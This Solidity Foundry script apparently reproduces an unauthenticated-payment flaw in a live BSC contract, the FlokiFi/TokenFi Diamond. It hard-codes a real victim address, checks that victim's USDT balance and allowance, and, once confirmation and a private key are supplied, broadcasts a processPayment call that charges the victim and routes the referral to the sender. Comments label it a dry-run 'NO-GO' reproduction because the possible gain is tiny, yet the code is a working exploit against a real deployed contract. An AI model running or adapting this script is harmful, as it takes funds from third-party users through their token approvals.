// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface ILockerDiamond {
    struct ProcessPaymentInput {
        bytes32 platformId;
        uint32[] services;
        uint32[] serviceAmounts;
        address referrer;
        address user;
        address tokenAddress;
    }
    struct Service {
        string name;
        uint256 usdPrice;
    }
    function processPayment(ProcessPaymentInput calldata input) external payable returns (uint256);
    function getPaymentId() external view returns (uint256);
    function paused() external view returns (bool);
    function getServiceByPlatformId(bytes32 platformId, uint256 serviceId)
        external
        view
        returns (Service memory);
}

/// @notice EX-350 (NO-GO) reproduction and preflight harness for the FlokiFi Locker /
/// TokenFi Diamond PaymentModuleFacet unauthenticated processPayment.
/// Dry-run by default. Broadcasts NOTHING unless CONFIRM_BROADCAST is exactly
/// YES_I_UNDERSTAND_EX350_NO_GO AND PRIVATE_KEY is supplied in env. Never prints keys.
/// Live state is USD dust (max single-call attacker gross $0.0048 vs ~$0.010 gas):
/// this package exists for auditability/reproduction, not as a profit recommendation.
contract EX350ProcessPayment {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant DIAMOND = 0xb8d8701589cE9cecbCEdc8DbDAdff30E987Ee0e8;
    address constant FACET = 0xeAcD0F384eFE97BddeB84B267cF44e6bAC6B955C;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    bytes32 constant LAUNCHPAD_PROJECT = 0x000000000000000000000038c58ebcf6ac8a6c4f35402a96b58635da27d912d5;
    address constant DEFAULT_VICTIM = 0xC29db73d066A65B24Cf90a4e375CD674eC5C476E;
    bytes32 constant CONFIRM = keccak256("YES_I_UNDERSTAND_EX350_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }
    function _log(string memory s, uint256 v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v));
        ok;
    }
    function _log(string memory s, address v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,address)", s, v));
        ok;
    }

    function run() external {
        require(block.chainid == 56, "ABORT: wrong chain id (want BSC 56)");
        require(DIAMOND.code.length == 209, "ABORT: Diamond runtime size changed");
        require(FACET.code.length == 20634, "ABORT: PaymentModuleFacet runtime size changed");
        require(
            keccak256(FACET.code) == 0x5c32fc6a1c3a79c415edca94c2e2086eec1111e258e7d25e9613703647340835,
            "ABORT: facet codehash changed"
        );
        require(!ILockerDiamond(DIAMOND).paused(), "ABORT: Diamond paused");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = pk != 0 ? vm.addr(pk) : address(0xA11CE);
        address victim = vm.envOr("VICTIM", DEFAULT_VICTIM);
        address referrer = vm.envOr("REFERRER", sender);
        uint32 units = uint32(vm.envOr("SERVICE_AMOUNT", uint256(24)));

        ILockerDiamond.Service memory svc = ILockerDiamond(DIAMOND).getServiceByPlatformId(LAUNCHPAD_PROJECT, 0);
        uint256 usdPrice = svc.usdPrice * units;
        require(usdPrice > 0 && usdPrice <= 0.024e18, "ABORT: guard is for live dust reproduction only");
        require(keccak256(bytes(svc.name)) == keccak256("buyTokens"), "ABORT: LaunchPad Project service changed");

        uint256 bal = IERC20(USDT).balanceOf(victim);
        uint256 allow = IERC20(USDT).allowance(victim, DIAMOND);
        require(bal >= usdPrice, "ABORT: victim USDT balance below computed charge");
        require(allow >= usdPrice, "ABORT: victim USDT allowance below computed charge");
        require(allow > 0 && bal > 0, "ABORT: no victim allowance/balance");

        _log("EX-350 NO-GO preflight OK. Live victim USDT balance:", bal);
        _log("Victim USDT allowance:", allow);
        _log("Computed charge (USDT wei):", usdPrice);
        _log("Victim:", victim);
        _log("DRY RUN - no broadcast unless CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX350_NO_GO + PRIVATE_KEY.");
        _log("Live dust max attacker gross 0.0048 USDT < ~0.0101 USD gas; verdict NO-GO.");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        bool armed = keccak256(bytes(confirm)) == CONFIRM && pk != 0;
        if (!armed) return;
        require(referrer == vm.addr(pk), "ABORT: REFERRER must equal sender EOA");
        require(victim != sender, "ABORT: victim must be third-party");

        uint32[] memory services = new uint32[](1);
        services[0] = 0;
        uint32[] memory amounts = new uint32[](1);
        amounts[0] = units;
        ILockerDiamond.ProcessPaymentInput memory input = ILockerDiamond.ProcessPaymentInput({
            platformId: LAUNCHPAD_PROJECT,
            services: services,
            serviceAmounts: amounts,
            referrer: referrer,
            user: victim,
            tokenAddress: USDT
        });
        uint256 pidBefore = ILockerDiamond(DIAMOND).getPaymentId();
        vm.startBroadcast(pk);
        uint256 paymentId = ILockerDiamond(DIAMOND).processPayment(input);
        vm.stopBroadcast();
        require(paymentId == pidBefore + 1, "ABORT: unexpected payment id");
        _log("BROADCASTED NO-GO dust reproduction, paymentId:", paymentId);
    }
}
